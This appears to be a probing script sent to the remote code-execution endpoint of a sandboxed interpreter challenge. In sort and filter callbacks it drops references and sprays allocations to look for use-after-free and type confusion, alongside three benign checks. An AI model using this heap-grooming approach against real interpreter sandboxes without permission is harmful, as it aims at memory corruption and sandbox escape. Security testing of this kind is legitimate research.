import httpx, json, time
client = httpx.Client(timeout=30)

# Test sort UAF with critical allocation timing
tests = [
    # Test 1: Create list, sort, and see if we can observe type confusion
    ("type_confusion", """nogc = []
data = list(range(50))
original_data = data

def sort_key(x):
    global nogc, data
    if x == 25:
        # Replace data to drop the ref
        # But the sort still has an internal reference...
        data = [999]
        # Now allocate tons of objects to fill freed slots
        for i in range(4500):
            nogc.append(b'x' * 16)  # Bytes might replace freed list
        print(f'nogc: {len(nogc)}')
        # Check if original_data was corrupted
        if len(original_data) != 50:
            print(f'CORRUPTED: len={len(original_data)}')
        else:
            # Check item types
            for i, item in enumerate(original_data):
                if type(item) is not int and type(item) is not bool:
                    print(f'  TYPE CHANGE at [{i}]: {type(item)} {item}')
    return x

data.sort(key=sort_key)
print(f'sort ok')
print(f'data: {data}')
print(f'original_data: {original_data}[:10]')"""),

    # Test 2: Using filter to try type confusion
    ("filter_uaf", """nogc = []
data = [1, 2, 3, 4, 5]

def filter_fn(x):
    global nogc
    if x == 3:
        for i in range(4500):
            nogc.append([i, i, i])
        print(f'nogc: {len(nogc)}')
    return True

result = list(filter(filter_fn, data))
print(f'result: {result}')
# Check types
for i, item in enumerate(result):
    if type(item) is not int:
        print(f'TYPE CHANGE [{i}]: {type(item)} {item}')"""),

    # Test 3: Can we trigger GC cycle collection?
    ("cycles", """# Create reference cycles
a = [1, 2]
b = [3, 4]
a.append(b)
b.append(a)
print(f'cycles created')
# These cycles should be collectible by tracing GC
# But tracing GC needs to be triggered
# Can we trigger it?
print(f'a: {a}')
print(f'len: {len(a)}, {len(b)}')"""),

    # Test 4: JSON serialization of tricky values
    ("json_dumps", """import json
try:
    r = json.dumps(42)
    print(r)
except Exception as e:
    print(f'error: {e}')"""),

    # Test 5: datetime
    ("datetime", """from datetime import datetime
try:
    now = datetime.now()
    print(now)
except Exception as e:
    print(f'error: {type(e).__name__}: {e}')"""),
]

for label, code in tests:
    if not code.strip(): continue
    try:
        r = client.post("https://hackmonty.com/run/",
            headers={"content-type": "application/json"},
            json={"code": code}, timeout=15)
        body = r.json()
        po = body.get("print_output", "").strip()
        err = body.get("error", "")
        output = body.get("output")
        kind = body.get("kind", "")
        print(f"=== {label} ===")
        if po:
            for line in po.split('\n'):
                print(f"  {line}")
        if err: print(f"  ERR: {err[:300]}")
        if output is not None:
            print(f"  OUTPUT: {str(output)[:200]}")
        if kind not in ("completed", "runtime_error"):
            print(f"  KIND: {kind}")
    except Exception as e:
        print(f"  ERROR: {e}")
    time.sleep(2)

client.close()
